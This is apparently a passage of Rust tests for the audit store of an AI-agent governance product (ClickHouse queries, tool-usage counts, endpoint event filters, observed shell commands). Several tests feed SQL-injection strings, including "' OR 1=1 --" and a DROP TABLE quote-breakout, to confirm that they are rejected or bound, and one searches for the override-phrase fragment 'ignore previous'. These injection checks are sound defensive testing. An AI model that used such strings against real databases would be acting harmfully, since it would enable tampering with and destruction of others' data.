            ..AuditEvent::default()
        };
        // Target user: web_search x3 (2 allow, 1 blocked); mcp/github/x x1 allow.
        let events = vec![
            mk(&user, "web_search", "allow"),
            mk(&user, "web_search", "allow"),
            mk(&user, "web_search", "blocked"),
            mk(&user, "mcp/github/create_issue", "allow"),
            // Other user's events must be excluded.
            mk(&other_user, "web_search", "allow"),
            mk(&other_user, "web_search", "blocked"),
        ];
        store.write_batch(&events).await.expect("write_batch");

        let rows = store
            .list_user_tool_usage(
                &tenant,
                Some(&agent),
                &user,
                Some(Utc::now() - chrono::Duration::hours(1)),
                Some(Utc::now() + chrono::Duration::hours(1)),
                100,
            )
            .await
            .expect("list_user_tool_usage");

        let web = rows
            .iter()
            .find(|r| r.tool == "web_search")
            .expect("web_search row");
        assert_eq!(web.event_count, 3, "only the target user's 3 rows");
        assert_eq!(web.denied_count, 1, "1 blocked");
        let mcp = rows
            .iter()
            .find(|r| r.tool == "mcp/github/create_issue")
            .expect("mcp row");
        assert_eq!(mcp.event_count, 1);
        assert_eq!(mcp.denied_count, 0);

        // An injection-shaped agent_user_id is rejected before any query runs.
        let err = store
            .list_user_tool_usage(&tenant, Some(&agent), "' OR 1=1 --", None, None, 100)
            .await;
        assert!(
            err.is_err(),
            "injection-shaped agent_user_id must be rejected"
        );

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// TELEM-1 — guards the SEMANTIC decision behind the fix, and always runs
    /// (the ClickHouse integration test below is env-gated and, as of 2026-08-01,
    /// cannot pass at all because `stub_tenant_schema_store` lazy-connects to a
    /// hardcoded unreachable Postgres URL — a pre-existing harness defect that
    /// also disables its sibling `list_user_tool_usage_scopes_to_user…`).
    #[test]
    fn tool_call_decision_event_types_exclude_observations() {
        // The observation row is the whole bug: it always stamps
        // `outcome='allowed'`, so counting it gives every block a phantom allow.
        assert!(
            !TOOL_CALL_DECISION_EVENT_TYPES.contains(&"llm_tool_call_observed"),
            "observations must never be counted as decisions"
        );
        // Every decision type must still be a recognised tool-call type, so the
        // two sets cannot drift apart.
        for t in TOOL_CALL_DECISION_EVENT_TYPES {
            assert!(
                TOOL_CALL_EVENT_TYPES.contains(t),
                "{t} must also be in TOOL_CALL_EVENT_TYPES"
            );
        }
        // And the decision set is exactly the tool-call set minus observations.
        let expected: Vec<&str> = TOOL_CALL_EVENT_TYPES
            .iter()
            .copied()
            .filter(|t| *t != "llm_tool_call_observed")
            .collect();
        assert_eq!(TOOL_CALL_DECISION_EVENT_TYPES.to_vec(), expected);
    }

    /// TELEM-1 — the per-user tool table must count tool-call VERDICTS only.
    ///
    /// Found live (2026-08-01): the R22 plane emits an observation row per tool call
    /// that ALWAYS carries `outcome='allowed'`, plus a separate verdict row. With no
    /// event_type predicate, a tool blocked on 100% of calls rendered as 50% allowed
    /// (the UI derives allowed = event_count - denied_count), and `llm_prompt_observed`
    /// rows put MODEL NAMES in the `tool` column so `gpt-4o` appeared as a tool.
    #[tokio::test]
    async fn list_user_tool_usage_counts_verdicts_not_observations() {
        use agentum_core::models::audit::AuditEventType;

        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping yel_telem1 verdict-only test");
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4().to_string();
        let agent = uuid::Uuid::new_v4().to_string();
        let user = uuid::Uuid::new_v4().to_string();

        let mk = |event_type: AuditEventType, tool: &str, outcome: &str| AuditEvent {
            tenant_id: tenant.clone(),
            agent_id: agent.clone(),
            agent_user_id: Some(user.clone()),
            event_type,
            tool: tool.to_string(),
            outcome: outcome.to_string(),
            ..AuditEvent::default()
        };

        // Exactly the shape R22 produces live.
        let events = vec![
            // A tool BLOCKED on both calls: each block is paired with an
            // observation stamped `allowed`.
            mk(
                AuditEventType::LlmToolCallObserved,
                "delete_bot_table",
                "allowed",
            ),
            mk(
                AuditEventType::LlmToolCallBlocked,
                "delete_bot_table",
                "blocked",
            ),
            mk(
                AuditEventType::LlmToolCallObserved,
                "delete_bot_table",
                "allowed",
            ),
            mk(
                AuditEventType::LlmToolCallBlocked,
                "delete_bot_table",
                "blocked",
            ),
            // A genuinely ALLOWED tool: observation + allow verdict.
            mk(
                AuditEventType::LlmToolCallObserved,
                "get_weather",
                "allowed",
            ),
            mk(AuditEventType::LlmToolCallAllowed, "get_weather", "allowed"),
            // NOT tools: a model name and an API path, both via llm_prompt_observed.
            mk(AuditEventType::LlmPromptObserved, "gpt-4o", "observed"),
            mk(AuditEventType::LlmPromptObserved, "/responses", "observed"),
        ];
        store.write_batch(&events).await.expect("write_batch");

        let rows = store
            .list_user_tool_usage(
                &tenant,
                Some(&agent),
                &user,
                Some(Utc::now() - chrono::Duration::hours(1)),
                Some(Utc::now() + chrono::Duration::hours(1)),
                100,
            )
            .await
            .expect("list_user_tool_usage");

        // A tool blocked on every call must show ZERO allowed.
        let del = rows
            .iter()
            .find(|r| r.tool == "delete_bot_table")
            .expect("delete_bot_table row");
        assert_eq!(del.event_count, 2, "2 decisions, not 4 rows");
        assert_eq!(del.denied_count, 2, "both blocked");
        assert_eq!(
            del.event_count - del.denied_count,
            0,
            "a tool blocked on 100% of calls must render as 0 allowed"
        );

        // A genuinely allowed tool still counts once, not twice.
        let weather = rows
            .iter()
            .find(|r| r.tool == "get_weather")
            .expect("get_weather row");
        assert_eq!(weather.event_count, 1, "1 decision, not 2 rows");
        assert_eq!(weather.denied_count, 0);

        // Model names and API paths are not tools.
        for ghost in ["gpt-4o", "/responses"] {
            assert!(
                !rows.iter().any(|r| r.tool == ghost),
                "{ghost} is not a tool and must not appear in the tool inventory"
            );
        }

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// US-5 (R3/e): `user_majority_customers` returns the most-frequent
    /// non-empty customer value per user over the window. Materialises a
    /// `dim_customer_id` column, inserts a 2-vs-1 split for one user, and
    /// asserts the majority wins. CH-gated.
    #[tokio::test]
    async fn user_majority_customers_picks_the_majority() {
        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping user_majority_customers_picks_the_majority");
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_schema().await.expect("schema");
        // Materialise the per-tenant customer dimension column so the majority
        // query sees a real column (the write path lands dims in dim_overflow;
        // here we ALTER + raw-INSERT to exercise the materialised-column path).
        store
            .client
            .query(
                // HARNESS-1: create it the way production does — MATERIALIZED
                // from `dim_overflow` (see the `dim_<name>` note at store.rs:10726).
                // A plain `DEFAULT ''` column diverged from production, and once
                // `ensure_schema()` actually ran it would already exist as
                // MATERIALIZED, making `ADD COLUMN IF NOT EXISTS` a silent no-op and
                // the subsequent explicit insert an ILLEGAL_COLUMN error.
                "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS dim_customer_id \
                 LowCardinality(String) MATERIALIZED dim_overflow['customer_id']",
            )
            .execute()
            .await
            .expect("materialise dim_customer_id");

        let tenant = uuid::Uuid::new_v4().to_string();
        let agent = uuid::Uuid::new_v4().to_string();
        let user = uuid::Uuid::new_v4().to_string();
        // 2x acme.com + 1x globex.com for `user` under `agent` → majority = acme.com.
        for (customer, n) in [("acme.com", 2), ("globex.com", 1)] {
            for _ in 0..n {
                let sql = format!(
                    // Write the SOURCE map; the MATERIALIZED column derives from it.
                    "INSERT INTO audit_events (event_id, tenant_id, agent_id, ts, event_type, \
                       agent_user_id, dim_overflow) \
                     VALUES (generateUUIDv4(), '{tenant}', '{agent}', now(), 'llm_call', \
                       '{user}', map('customer_id', '{customer}'))"
                );
                store
                    .client
                    .query(&sql)
                    .execute()
                    .await
                    .expect("insert row");
            }
        }
        // US-7d-1 (scoping): a DIFFERENT agent, same tenant + user, all
        // globex.com. If the aggregate weren't agent-scoped it would flip the
        // majority to globex; the per-agent scope must exclude these rows.
        let other_agent = uuid::Uuid::new_v4().to_string();
        for _ in 0..5 {
            let sql = format!(
                "INSERT INTO audit_events (event_id, tenant_id, agent_id, ts, event_type, \
                   agent_user_id, dim_overflow) \
                 VALUES (generateUUIDv4(), '{tenant}', '{other_agent}', now(), 'llm_call', \
                   '{user}', map('customer_id', 'globex.com'))"
            );
            store
                .client
                .query(&sql)
                .execute()
                .await
                .expect("insert other-agent row");
        }

        let map = store
            .user_majority_customers(
                &tenant,
                &agent,
                Utc::now() - chrono::Duration::hours(1),
                "dim_customer_id",
            )
            .await
            .expect("user_majority_customers");
        assert_eq!(
            map.get(&user).map(String::as_str),
            Some("acme.com"),
            "majority customer for the user is acme.com (2 vs 1) under `agent`, \
             NOT globex (the other agent's 5 rows must be excluded): {map:?}"
        );

        // A non-materialised column degrades to an empty map, not an error.
        let empty = store
            .user_majority_customers(&tenant, &agent, Utc::now(), "dim_never_declared")
            .await
            .expect("degrades gracefully");
        assert!(empty.is_empty());

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    /// The `bf_project` skip-index lands on the schema and
    /// `ensure_endpoint_audit_schema` is idempotent on a second run.
    /// Also confirms the body-search indexes (`bf_body_token` /
    /// `bf_body_ngram`) still create alongside, so the added
    /// ALTER does not regress the index ordering.
    #[tokio::test]
    async fn ws_mc_06_bf_project_index_created_and_idempotent() {
        let Some(url) = maybe_url() else {
            eprintln!(
                "CLICKHOUSE_URL unset; skipping ws_mc_06_bf_project_index_created_and_idempotent"
            );
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        // First run.
        store
            .ensure_endpoint_audit_schema()
            .await
            .expect("schema 1");
        // Second run must be idempotent — no error.
        store
            .ensure_endpoint_audit_schema()
            .await
            .expect("schema 2 must be idempotent");

        // Confirm bf_project AND the body-search indexes exist.
        let names: Vec<String> = store
            .client
            .query(
                "SELECT name FROM system.data_skipping_indices \
                 WHERE database = ? AND table = 'endpoint_audit_events'",
            )
            .bind(&db)
            .fetch_all::<String>()
            .await
            .expect("data_skipping_indices");
        let has_bf_project = names.iter().any(|n| n == "bf_project");
        let has_bf_body_token = names.iter().any(|n| n == "bf_body_token");
        let has_bf_body_ngram = names.iter().any(|n| n == "bf_body_ngram");
        assert!(has_bf_project, "bf_project missing; got names: {names:?}");
        assert!(
            has_bf_body_token,
            "R36 bf_body_token missing — WS-MC-06 regressed R36; got: {names:?}"
        );
        assert!(
            has_bf_body_ngram,
            "R36 bf_body_ngram missing — WS-MC-06 regressed R36; got: {names:?}"
        );

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    #[tokio::test]
    async fn endpoint_filter_by_kind() {
        let Some(url) = maybe_url() else {
            eprintln!("CLICKHOUSE_URL unset; skipping endpoint_filter_by_kind");
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");

        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        store.ensure_endpoint_audit_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4();
        let device = uuid::Uuid::new_v4();
        let now = Utc.with_ymd_and_hms(2026, 5, 1, 12, 0, 0).unwrap();

        let mixed = vec![
            sample_row(tenant, device, "decision_emitted", None, &[], now),
            sample_row(
                tenant,
                device,
                "prompt_dlp_finding",
                None,
                &["email"],
                now + chrono::Duration::seconds(1),
            ),
            sample_row(
                tenant,
                device,
                "decision_emitted",
                None,
                &[],
                now + chrono::Duration::seconds(2),
            ),
        ];
        store.insert_endpoint_batch(&mixed).await.expect("insert");

        let filter = EndpointEventFilter {
            tenant_id: Some(tenant),
            device_id: Some(device),
            agent_id: None,
            kind: Some("prompt_dlp_finding".to_string()),
            from: now - chrono::Duration::hours(1),
            to: now + chrono::Duration::hours(1),
            limit: 1000,
            body_contains: None,
            body_substr: None,
            payload_substr: None,
            exclude_kinds: None,
            ..Default::default()
        };
        let got = store.query_endpoint_events(&filter).await.expect("query");
        assert_eq!(got.len(), 1, "kind filter should isolate one row");
        assert_eq!(got[0].kind, "prompt_dlp_finding");
        assert_eq!(got[0].pii_kinds, vec!["email".to_string()]);

        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }

    #[test]
    fn datetime_micros_round_trip() {
        // The wire conversion must preserve microsecond precision so
        // sub-second `occurred_at` ordering stays stable across insert →
        // query. Pick a non-second-aligned timestamp to catch truncation.
        let original = Utc.timestamp_micros(1_700_000_000_123_456).unwrap();
        let micros = datetime_to_micros(original);
        let back = datetime_from_micros(micros);
        assert_eq!(original, back);
    }

    #[tokio::test]
    async fn invalid_kind_filter_is_rejected_without_running_query() {
        // `ch_string_safe` rejects ' and \. Confirm the guard fires before
        // the SQL is shipped to the server (no network needed).
        // We can't construct a `ClickHouseAuditStore` without a URL, so
        // exercise the predicate-builder branch via a stub: any URL parses,
        // the rejection happens before `client.query` is awaited.
        let store = ClickHouseAuditStore::new(
            "http://localhost:8123",
            "default",
            stub_tenant_schema_store(),
            stub_agent_resolver(),
            stub_device_resolver(),
            Arc::new(UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        let filter = EndpointEventFilter {
            tenant_id: Some(uuid::Uuid::new_v4()),
            device_id: None,
            agent_id: None,
            kind: Some("evil'kind".to_string()),
            from: Utc::now() - chrono::Duration::hours(1),
            to: Utc::now(),
            limit: 100,
            body_contains: None,
            body_substr: None,
            payload_substr: None,
            exclude_kinds: None,
            ..Default::default()
        };
        // The function is async but the rejection happens on the
        // synchronous early-return path before `client.query` is awaited.
        let res = store.query_endpoint_events(&filter).await;
        assert!(matches!(res, Err(AgentumError::AuditQuery(_))));
    }

    fn base_filter(now: DateTime<Utc>) -> EndpointEventFilter {
        EndpointEventFilter {
            tenant_id: Some(uuid::Uuid::new_v4()),
            device_id: None,
            agent_id: None,
            kind: None,
            from: now - chrono::Duration::hours(1),
            to: now,
            limit: 100,
            body_contains: None,
            body_substr: None,
            payload_substr: None,
            exclude_kinds: None,
            ..Default::default()
        }
    }

    #[test]
    fn body_contains_predicate_trails_tenant_and_time() {
        // Tenant + time predicates lead; the token search trails
        // so the `bf_body_token` skip index prunes within the partition.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            body_contains: Some("secret-token".to_string()),
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        assert_eq!(conds[0], "tenant_id = ?", "tenant predicate must lead");
        assert!(
            conds[1].starts_with("occurred_at >="),
            "time range must precede body search, got {:?}",
            conds
        );
        let token_idx = conds
            .iter()
            .position(|c| c.contains("hasTokenCaseInsensitive"))
            .expect("token predicate present");
        assert_eq!(
            token_idx,
            conds.len() - 1,
            "body_contains predicate must be the LAST condition: {:?}",
            conds
        );
        assert_eq!(
            conds[token_idx], "hasTokenCaseInsensitive(assumeNotNull(body_redacted), ?)",
            "value must be a bound `?`, never inlined"
        );
    }

    #[test]
    fn body_substr_predicate_trails_tenant_and_time() {
        let now = Utc::now();
        let filter = EndpointEventFilter {
            body_substr: Some("ignore previous".to_string()),
            payload_substr: None,
            exclude_kinds: None,
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        assert_eq!(conds[0], "tenant_id = ?");
        let sub_idx = conds
            .iter()
            .position(|c| c.contains("positionCaseInsensitive"))
            .expect("substr predicate present");
        assert_eq!(
            sub_idx,
            conds.len() - 1,
            "body_substr predicate must be the LAST condition: {:?}",
            conds
        );
        assert_eq!(
            conds[sub_idx],
            "positionCaseInsensitive(assumeNotNull(body_redacted), ?) > 0"
        );
    }

    #[test]
    fn payload_substr_targets_payload_not_body_redacted() {
        // R57 follow-up: the `decision` filter keys on `payload` (always
        // populated) — NOT `body_redacted` (NULL for decision_emitted). The
        // predicate must target `payload` with no `assumeNotNull`, and trail
        // tenant/time like the body predicates.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            payload_substr: Some("\"decision\":\"deny\"".to_string()),
            exclude_kinds: None,
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        assert_eq!(conds[0], "tenant_id = ?");
        let idx = conds
            .iter()
            .position(|c| c == "positionCaseInsensitive(payload, ?) > 0")
            .expect("payload predicate present, over `payload` not `body_redacted`");
        assert_eq!(
            idx,
            conds.len() - 1,
            "payload_substr predicate must be LAST: {conds:?}"
        );
        // Must NOT accidentally target body_redacted.
        assert!(
            !conds.iter().any(|c| c.contains("body_redacted")),
            "payload_substr must not reference body_redacted: {conds:?}"
        );
    }

    #[test]
    fn body_search_combines_after_device_and_kind() {
        // device + kind + both body params: ordering is
        // tenant, device, kind, time-from, time-to, body_contains, body_substr.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            device_id: Some(uuid::Uuid::new_v4()),
            kind: Some("prompt_dlp_finding".to_string()),
            body_contains: Some("alpha".to_string()),
            body_substr: Some("beta".to_string()),
            payload_substr: None,
            exclude_kinds: None,
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        assert_eq!(conds[0], "tenant_id = ?");
        assert_eq!(conds[1], "device_id = ?");
        assert_eq!(conds[2], "kind = 'prompt_dlp_finding'");
        assert!(conds[3].starts_with("occurred_at >="));
        assert!(conds[4].starts_with("occurred_at <="));
        assert_eq!(
            conds[5],
            "hasTokenCaseInsensitive(assumeNotNull(body_redacted), ?)"
        );
        assert_eq!(
            conds[6],
            "positionCaseInsensitive(assumeNotNull(body_redacted), ?) > 0"
        );
    }

    #[test]
    fn body_search_injection_attempt_is_bound_not_inlined() {
        // A quote-breakout / DROP attempt in the body arg must NEVER
        // appear in the generated SQL fragment — it travels as a bound
        // `?` value (clickhouse-crate value bind), so the predicate
        // string is the SAME regardless of payload. This is the same
        // injection-safe path the UUID filters use.
        let now = Utc::now();
        let evil = "'); DROP TABLE endpoint_audit_events;--";
        let filter = EndpointEventFilter {
            body_contains: Some(evil.to_string()),
            body_substr: Some(evil.to_string()),
            payload_substr: None,
            exclude_kinds: None,
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        let joined = conds.join(" AND ");
        assert!(
            !joined.contains("DROP TABLE"),
            "user payload must not be inlined into SQL: {joined}"
        );
        assert!(
            !joined.contains('\''),
            "no raw quote from the payload may reach the SQL string: {joined}"
        );
        assert!(joined.contains("hasTokenCaseInsensitive(assumeNotNull(body_redacted), ?)"));
        assert!(joined.contains("positionCaseInsensitive(assumeNotNull(body_redacted), ?) > 0"));
    }

    // ─── R57 — severity filter + bind-order parity ───────────────────

    #[test]
    fn r57_severity_predicate_present_when_some_absent_when_none() {
        let now = Utc::now();

        // Absent → no severity predicate at all.
        let none = build_endpoint_event_conditions(&base_filter(now)).expect("builds");
        assert!(
            !none.iter().any(|c| c.starts_with("severity =")),
            "no severity predicate when severity is None: {none:?}"
        );

        // Present → exactly `severity = '<safe>'`, inlined behind
        // `ch_string_safe` like `kind`.
        let filter = EndpointEventFilter {
            severity: Some("critical".to_string()),
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        assert!(
            conds.iter().any(|c| c == "severity = 'critical'"),
            "severity predicate inlined: {conds:?}"
        );
    }

    #[test]
    fn r57_severity_emitted_between_kind_and_time() {
        // Ordering contract: severity follows kind and precedes the time
        // bounds, so its inlined predicate (no `?`) never perturbs the
        // positional bind sequence the time-leading body predicates rely
        // on.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            kind: Some("decision_emitted".to_string()),
            severity: Some("high".to_string()),
            ..base_filter(now)
        };
        let conds = build_endpoint_event_conditions(&filter).expect("builds");
        let kind_idx = conds
            .iter()
            .position(|c| c == "kind = 'decision_emitted'")
            .expect("kind predicate present");
        let sev_idx = conds
            .iter()
            .position(|c| c == "severity = 'high'")
            .expect("severity predicate present");
        let time_idx = conds
            .iter()
            .position(|c| c.starts_with("occurred_at >="))
            .expect("time predicate present");
        assert!(
            kind_idx < sev_idx && sev_idx < time_idx,
            "order must be kind < severity < time: {conds:?}"
        );
    }

    #[test]
    fn r57_severity_rejects_quote_injection() {
        // Same `ch_string_safe` guard as `kind` — a quote/backslash in
        // severity is rejected at build time, never inlined.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            severity: Some("crit'ical".to_string()),
            ..base_filter(now)
        };
        let res = build_endpoint_event_conditions(&filter);
        assert!(
            matches!(res, Err(AgentumError::AuditQuery(_))),
            "quote in severity must be rejected"
        );
    }

    #[test]
    fn r57_bind_order_parity_count_scope_is_query_prefix() {
        // The count-by scope builder emits a `?` for the SAME scope
        // predicates as the full builder, in the SAME relative order
        // (tenant, device, agent, workspace, project) — so the shared
        // `bind_endpoint_event_filter` (whose body-arg binds are absent
        // when body_* are None, as they always are on the count-by path)
        // binds the exact prefix. We assert the count-by `?`-bearing
        // predicates are a positional prefix of the full builder's
        // `?`-bearing predicates.
        let now = Utc::now();
        let filter = EndpointEventFilter {
            device_id: Some(uuid::Uuid::new_v4()),
            agent_id: Some(uuid::Uuid::new_v4()),
            project_id: Some(uuid::Uuid::new_v4()),
            kind: Some("decision_emitted".to_string()),
            severity: Some("high".to_string()),
            ..base_filter(now)
        };
        let full = build_endpoint_event_conditions(&filter).expect("builds");
        let scope = build_endpoint_scope_conditions(&filter);

        // Extract only the `?`-bearing predicates from each, in order.
        let placeholders_of = |conds: &[String]| -> Vec<String> {
            conds.iter().filter(|c| c.contains('?')).cloned().collect()
        };
        let full_binds = placeholders_of(&full);
        let scope_binds = placeholders_of(&scope);
        assert!(
            full_binds.starts_with(&scope_binds),
            "count-by scope `?` predicates must be a positional prefix of the \
             full query `?` predicates.\n full: {full_binds:?}\n scope: {scope_binds:?}"
        );
        // And the scope predicates carry exactly tenant+device+agent+project
        // `?`s (no body, no kind/severity which are inlined).
        assert_eq!(
            scope_binds,
            vec![
                "tenant_id = ?".to_string(),
                "device_id = ?".to_string(),
                "agent_id = ?".to_string(),
                "project_id = ?".to_string(),
            ],
            "scope `?` predicates: {scope_binds:?}"
        );
    }

    // ── Task C: observed shell commands ─────────────────────────────────────

    /// Every observed-commands statement is tenant + workspace + project
    /// scoped, binds optional agent/device as `?`, and reads the Task-B
    /// payload paths.
    #[test]
    fn observed_commands_sql_is_scoped_and_reads_task_b_paths() {
        for (has_agent, has_device) in [(false, false), (true, false), (false, true), (true, true)]
        {
            let (actions, unanalyzable) = observed_commands_sql(has_agent, has_device, 1, 2, 51);
            for sql in [&actions, &unanalyzable] {
                let binds: Vec<&str> = [
                    "tenant_id = ?",
                    "workspace_id = ?",
                    "project_id = ?",
                    "agent_id = ?",
                    "device_id = ?",
                ]
                .into_iter()
                .filter(|p| sql.contains(p))
                .collect();
                let mut want = vec!["tenant_id = ?", "workspace_id = ?", "project_id = ?"];
                if has_agent {
                    want.push("agent_id = ?");
                }
                if has_device {
                    want.push("device_id = ?");
                }
                assert_eq!(binds, want, "bind predicates: {sql}");
                // Positional bind order must be tenant, workspace, project, agent, device.
                let pos: Vec<usize> = want.iter().filter_map(|p| sql.find(p)).collect();
                assert!(pos.windows(2).all(|w| w[0] < w[1]), "bind order: {sql}");
                assert_eq!(sql.matches('?').count(), want.len(), "{sql}");
                assert!(sql.contains("kind = 'decision_emitted'"));
                assert!(sql.contains("fromUnixTimestamp64Micro(1)"));
                assert!(sql.contains("fromUnixTimestamp64Micro(2)"));
                assert!(sql.contains("LIMIT 51"));
                assert!(sql.contains("FROM endpoint_audit_events"));
            }
            assert!(actions.contains("'kind', 'detail', 'sub_actions'"));
            assert!(actions.contains("ARRAY JOIN"));
            assert!(unanalyzable.contains("'kind', 'detail', 'unanalyzable_reason'"));
            // R01: v2 reason codes and the latest facts.
            assert!(unanalyzable.contains("'kind', 'detail', 'unanalyzable_reasons'"));
            assert!(actions.contains("JSONExtractRaw(sub, 'facts')"));
        }
    }

    /// R01 — live ClickHouse: the observed-commands query returns the latest
    /// v2 `facts` per action (none for a v1 row) and buckets the v2
    /// `unanalyzable_reasons` codes next to the v1 `unanalyzable_reason`.
    /// Gated on `CLICKHOUSE_URL`/`TEST_CLICKHOUSE_URL` (+ `TEST_DATABASE_URL`).
    #[tokio::test]
    async fn ch_observed_commands_v2_facts_and_reasons() {
        let Some(url) = maybe_url() else {
            return;
        };
        let db = format!("agentum_test_{}", uuid::Uuid::new_v4().simple());
        let mk = |database: &str| {
            ClickHouseAuditStore::new(
                &url,
                database,
                stub_tenant_schema_store(),
                stub_agent_resolver(),
                stub_device_resolver(),
                Arc::new(UsageEmitter::disabled()),
                stub_tier_resolver(),
            )
        };
        mk("default")
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create database");
        let store = mk(&db);
        store.ensure_endpoint_audit_schema().await.expect("schema");

        let tenant = uuid::Uuid::new_v4();
        let ws = uuid::Uuid::new_v4();
        let proj = uuid::Uuid::new_v4();
        let agent = uuid::Uuid::new_v4();
        let now = Utc::now();
        // Written straight to the table (like
        // `observed_commands_aggregates_fixture_rows`): the batch writer would
        // quarantine rows whose scope the stub resolvers cannot resolve.
        let ev = |detail: serde_json::Value, at: DateTime<Utc>| EndpointAuditRowWire {
            tenant_id: tenant,
            workspace_id: Some(ws),
            project_id: Some(proj),
            fleet_id: None,
            device_id: uuid::Uuid::new_v4(),
            agent_id: agent,
            event_id: uuid::Uuid::new_v4(),
            occurred_at: at.timestamp_micros(),
            received_at: at.timestamp_micros(),
            kind: "decision_emitted".to_string(),
            severity: "info".to_string(),
            payload: serde_json::json!({"kind": {"type": "decision_emitted", "decision": "allow",
                "detail": detail}})
            .to_string(),
            body_redacted: None,
            pii_kinds: vec![],
            segment_id: uuid::Uuid::new_v4(),
            tenant_tier: "paid".to_string(),
            severity_band: String::new(),
            health_state: String::new(),
            anomaly_kind: String::new(),
        };
        let rows = vec![
            // v1 row (no facts) for kubectl:get, older.
            ev(
                serde_json::json!({"tool_name": "bash", "command_redacted": "kubectl get pods",
                    "sub_actions": [{"action": "tool:bash:kubectl:get", "decision": "allow"}]}),
                now - chrono::Duration::seconds(30),
            ),
            // v2 row with facts, newer.
            ev(
                serde_json::json!({"tool_name": "bash", "command_redacted": "kubectl --context r1 get pods",
                    "unanalyzable_reasons": ["dynamic_command_name"],
                    "sub_actions": [
                        {"action": "tool:bash:kubectl:get", "decision": "allow", "kind": "exec",
                         "facts": {"kind": "exec", "kube": {"context": "r1"}, "floor": []}},
                        {"action": "tool:bash:@unanalyzable", "decision": "deny", "kind": "unanalyzable",
                         "facts": {"kind": "unanalyzable", "reasons": ["dynamic_command_name"]}}]}),
                now - chrono::Duration::seconds(10),
            ),
            // v1-only action.
            ev(
                serde_json::json!({"tool_name": "bash", "command_redacted": "ls",
                    "unanalyzable_reason": "unanalyzable shell command: command substitution",
                    "sub_actions": [{"action": "tool:bash:ls", "decision": "allow"}]}),
                now - chrono::Duration::seconds(20),
            ),
        ];
        let mut insert = store
            .client
            .insert("endpoint_audit_events")
            .expect("insert handle");
        for r in &rows {
            insert.write(r).await.expect("write row");
        }
        insert.end().await.expect("insert end");

        let got = store
            .query_observed_commands(&ObservedCommandsFilter {
                tenant_id: tenant.to_string(),
                workspace_id: ws.to_string(),
                project_id: proj.to_string(),
                agent_id: Some(agent.to_string()),
                device_id: None,
                from_ts: now - chrono::Duration::hours(1),
                to_ts: now + chrono::Duration::seconds(1),
                limit: 50,
            })
            .await
            .expect("query");
        let kube = got
            .actions
            .iter()
            .find(|r| r.action == "tool:bash:kubectl:get")
            .expect("kubectl row");
